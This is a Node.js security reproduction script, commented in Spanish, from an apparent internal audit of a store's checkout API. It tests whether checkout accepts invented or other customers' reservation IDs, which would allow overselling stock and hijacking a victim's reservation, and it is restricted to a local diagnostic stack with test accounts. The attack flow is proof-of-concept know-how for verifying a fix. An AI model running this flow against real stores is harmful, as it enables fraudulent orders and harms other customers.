/**
 * T1.3 (SGO3-14): el checkout acepta `reservationId` en el cuerpo sin verificar
 * que exista ni que sea del cliente (checkout.service.ts:133-147, 356-362;
 * inventory-reservation.adapter.ts:58-60).
 *
 *   (a) reservationId inventado: ¿se crea la orden sin reservar stock? ¿se puede
 *       vender más de lo que hay?
 *   (b) reservationId de OTRO cliente: ¿se consume su reserva? ¿qué le pasa a él?
 * Ambos con PayKlik y con crédito. Solo pila local sgo-diag (lib/repro.mjs).
 *
 * Uso (desde la raíz del repositorio, con las variables de README.md):
 *   node Fase3/security/repro/t13-reservation-id.mjs
 */
import { randomUUID } from 'node:crypto';
import {
  assertLocalTarget, balance, brief, cleanupRun, createClient, db, fillCart, login, prepareRun, verdict,
} from './lib/repro.mjs';

const env = process.env;
const STOCK = 2;

function checkoutBody(paymentMode, location, reservationId) {
  return {
    paymentMode, channel: 'WEB', reservationId,
    delivery: { method: 'STORE_PICKUP', storeLocationId: location, recipientName: 'Cliente de prueba' },
  };
}

async function reservationOf(call, token, id) {
  const res = await call('GET', `/reservations/${id}`, { token });
  return res.status === 200 ? res.body.status : `HTTP ${res.status}`;
}

async function main() {
  const baseUrl = assertLocalTarget(env);
  const call = createClient(baseUrl);
  const database = db(env);
  const run = prepareRun({ users: 4, creditUsers: 2, contentionStock: STOCK, env });
  const results = [];
  try {
    const password = env.LOAD_CLIENT_PASSWORD;
    // u1 = atacante de (a) y (b) PayKlik; u2 = atacante de (b) crédito, elegible y sin
    // órdenes previas (las órdenes sin pagar de (a) vuelven inelegible a u1);
    // u3 = víctima; u4 = comprador legítimo. u1 y u2 son los clientes calentados.
    const [attacker, creditAttacker, victim, buyer] = await Promise.all(run.emails.map((email) => login(call, email, password)));
    const { contention, throughput, location } = run;
    const key = (name) => `sec-${run.runId}-${name}`;

    // ---------- (a) reservationId inventado ----------
    console.log(`\n=== (a) reservationId inventado; SKU de contención con ${STOCK} unidades ===`);
    const before = balance(database, contention.skuId, location);
    console.log(`saldo inicial: ${JSON.stringify(before)}`);
    // Crédito primero: las órdenes PayKlik sin pagar que siguen vuelven inelegible
    // al cliente (POLICY_CRITERIA_NOT_MET) en cuanto el ERP registra las ventas.
    await fillCart(call, attacker, contention.skuId, 1);
    const creditPhantom = await call('POST', '/checkouts', {
      token: attacker, idempotencyKey: key('a-credit'), body: checkoutBody('CREDIT_30_DAYS', location, randomUUID()),
    });
    console.log(`checkout de crédito con reserva inventada: HTTP ${creditPhantom.status}, orden ${creditPhantom.body?.order?.status ?? brief(creditPhantom.body)}`);
    const phantom = [];
    for (let i = 1; i <= STOCK + 1; i += 1) {
      await fillCart(call, attacker, contention.skuId, 1);
      const res = await call('POST', '/checkouts', {
        token: attacker, idempotencyKey: key(`a-payklik-${i}`), body: checkoutBody('PAYKLIK', location, randomUUID()),
      });
      phantom.push(res);
      console.log(`checkout PayKlik ${i} con reserva inventada: HTTP ${res.status}, orden ${res.body?.order?.status ?? brief(res.body)}`);
    }
    const after = balance(database, contention.skuId, location);
    console.log(`saldo tras ${STOCK + 2} checkouts con reserva inventada: ${JSON.stringify(after)}`);

    // Un comprador legítimo todavía puede reservar todo el stock.
    await fillCart(call, buyer, contention.skuId, STOCK);
    const legit = await call('POST', '/reservations', { token: buyer, idempotencyKey: key('a-legit'), body: {} });
    console.log(`reserva legítima de ${STOCK} unidades después: HTTP ${legit.status} (${legit.body?.status ?? brief(legit.body)})`);
    if (legit.status < 300) await call('POST', `/reservations/${legit.body.id}/release`, { token: buyer });

    // Pagar una orden fantasma: ¿qué pasa con el inventario al confirmarse?
    const firstPhantom = phantom.find((res) => res.status < 300)?.body?.order?.id;
    if (firstPhantom) {
      const pay = await call('POST', `/orders/${firstPhantom}/payments`, {
        token: attacker, idempotencyKey: key('a-pay'), body: { method: 'CARD', paymentToken: 'tok_load_visa' },
      });
      await new Promise((resolve) => setTimeout(resolve, 20000));
      const order = await call('GET', `/orders/${firstPhantom}`, { token: attacker });
      console.log(`pago de una orden fantasma: HTTP ${pay.status} (${pay.body?.status ?? brief(pay.body)}); estado 20 s después: ${order.body?.status}`);
      console.log(`saldo tras el pago: ${JSON.stringify(balance(database, contention.skuId, location))}`);
    }

    const ordersCreated = phantom.filter((res) => res.status < 300).length + (creditPhantom.status < 300 ? 1 : 0);
    const reservedUnchanged = after.reserved === before.reserved && after.available === before.available;
    results.push(verdict('T1.3a',
      ordersCreated === STOCK + 2 && reservedUnchanged && legit.status < 300 ? 'REPRODUCIDO'
        : ordersCreated > 0 ? 'PARCIAL' : 'NO REPRODUCIDO',
      `${ordersCreated} órdenes (PayKlik y crédito) con reserva inventada; reservado ${before.reserved}→${after.reserved}, `
      + `disponible ${before.available}→${after.available}; después otro cliente reservó las ${STOCK} unidades (HTTP ${legit.status}).`));

    // ---------- (b) reservationId de otro cliente ----------
    for (const mode of ['PAYKLIK', 'CREDIT_30_DAYS']) {
      console.log(`\n=== (b) reservationId de otro cliente, ${mode} ===`);
      await fillCart(call, victim, throughput.skuId, 1);
      const reserve = await call('POST', '/reservations', { token: victim, idempotencyKey: key(`b-${mode}-victim`), body: {} });
      if (reserve.status >= 300) throw new Error(`La víctima no pudo reservar: HTTP ${reserve.status} ${brief(reserve.body)}`);
      const victimReservation = reserve.body.id;
      const tpBefore = balance(database, throughput.skuId, location);
      console.log(`víctima reservó 1 unidad: ${await reservationOf(call, victim, victimReservation)}; saldo ${JSON.stringify(tpBefore)}`);

      const thief = mode === 'PAYKLIK' ? attacker : creditAttacker;
      await fillCart(call, thief, throughput.skuId, 1);
      const steal = await call('POST', '/checkouts', {
        token: thief, idempotencyKey: key(`b-${mode}-attacker`), body: checkoutBody(mode, location, victimReservation),
      });
      const stateAfterSteal = await reservationOf(call, victim, victimReservation);
      console.log(`checkout del atacante con la reserva ajena: HTTP ${steal.status}, orden ${steal.body?.order?.status ?? brief(steal.body)}, `
        + `reservationId en su orden = reserva de la víctima: ${steal.body?.order?.reservationId === victimReservation}`);
      console.log(`reserva de la víctima tras el checkout ajeno: ${stateAfterSteal}`);

      // ¿Qué le pasa a la víctima después?
      const release = await call('POST', `/reservations/${victimReservation}/release`, { token: victim });
      console.log(`la víctima intenta liberarla: HTTP ${release.status} (${release.body?.status ?? brief(release.body)})`);
      // Si la víctima la liberó, comprueba si el checkout acepta una reserva RELEASED.
      const victimCheckout = await call('POST', '/checkouts', {
        token: victim, idempotencyKey: key(`b-${mode}-victim-checkout`), body: checkoutBody('PAYKLIK', location, victimReservation),
      });
      console.log(`la víctima hace su checkout con su reserva: HTTP ${victimCheckout.status} (${victimCheckout.body?.order?.status ?? brief(victimCheckout.body)})`);
      const [shared] = database.query(`
        SELECT count(*)::int AS orders FROM orders.orders WHERE reservation_id = :'reservation_id'
      `, { reservation_id: victimReservation });
      console.log(`órdenes que apuntan a la reserva de la víctima: ${shared.orders}; saldo ${JSON.stringify(balance(database, throughput.skuId, location))}`);

      const consumed = steal.status < 300 && stateAfterSteal === 'CONSUMED';
      results.push(verdict(`T1.3b ${mode}`,
        consumed ? 'REPRODUCIDO' : steal.status < 300 ? 'PARCIAL' : 'NO REPRODUCIDO',
        `checkout ajeno HTTP ${steal.status}; reserva de la víctima ${stateAfterSteal} antes de su compra; `
        + `liberarla: HTTP ${release.status}; ${shared.orders} órdenes comparten la reserva.`));
    }
  } finally {
    cleanupRun(run.runId, env);
  }
  console.log('\nResumen:');
  for (const result of results) console.log(`  ${result.id}: ${result.outcome}`);
}

main().catch((error) => {
  console.error(error.message);
  process.exitCode = 1;
});
